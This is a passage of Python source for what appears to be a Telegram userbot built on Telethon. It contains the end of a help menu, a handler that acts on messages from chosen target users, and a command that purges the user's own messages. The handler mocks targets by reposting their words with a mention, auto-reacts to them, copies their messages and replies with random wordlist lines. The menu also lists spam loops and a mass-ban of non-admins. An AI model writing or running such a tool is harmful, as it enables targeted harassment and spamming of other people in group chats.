        f"  .r  <user> <emoji>      auto react to target message (any group)\n"
        f"  .c  <user>              copy target messages\n"
        f"\n"
        f"[ other ]\n"
        f"  .i             full indicator simulation loop (typing/video/sticker/game/etc.)\n"
        f"  .t    [key]    stop all or one (fuck, ar, sl, m, sc, i, am, ae, r, c)\n"
        f"  .ping          latency + uptime\n"
        f"  .purge         wipe all recent messages\n"
        f"  .massban       ban non-admins in groups (need admin permission)\n"
        f"  .h             help menu\n"
    )
    try:
        await client.send_message(event.chat_id, text)
    except Exception as e:
        print(f"h: {e}")
    await safe_delete(event)


@client.on(events.NewMessage())
async def incoming_handler(event):
    try:
        if event.out:
            return
        sender = await event.get_sender()
        if not sender:
            return
        chat_id = event.chat_id
        uid = sender.id

        if (chat_id, uid) in AUTO_MOCK:
            if event.raw_text:
                mocked = ta_ng_ina(event.raw_text)
                mocked_esc = html.escape(mocked)
                placeholder = AUTO_MOCK[(chat_id, uid)]
                mention = mention_html(sender, placeholder)
                await client.send_message(
                    chat_id,
                    f'"{mocked_esc}" sabi ni {mention}',
                    parse_mode="html",
                )

        if AUTO_REACT.get(uid):
            emoji = AUTO_REACT[uid]
            try:
                await send_reaction(event, emoji)
            except FloodWaitError as e:
                print(f"r flood {e.seconds}s")
            except Exception as e:
                print(f"r fail: {e}")

        if COPY_USER.get((chat_id, uid)):
            if event.raw_text:
                await client.send_message(chat_id, event.raw_text)

        if AE_TARGETS.get((chat_id, uid)):
            if WORDLIST:
                line = random.choice(WORDLIST)
                await event.reply(line)
    except Exception as e:
        print(f"incoming: {e}")


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.purge$"))
async def purge_cmd(event):
    chat_id = event.chat_id
    ids = []
    try:
        async for m in client.iter_messages(chat_id, from_user="me", limit=1000):
            m_date = m.date if m.date.tzinfo else m.date.replace(tzinfo=timezone.utc)
            if m_date >= START_TIME:
                ids.append(m.id)
            else:
                break
        for i in range(0, len(ids), 100):
            chunk = ids[i:i + 100]
            try:
                await client.delete_messages(chat_id, chunk)
            except Exception:
                for mid in chunk:
                    try:
                        await client.delete_messages(chat_id, [mid])
                    except Exception:
                        pass
    except Exception as e:
        print(f"purge: {e}")


with client:
    client.run_until_disconnected()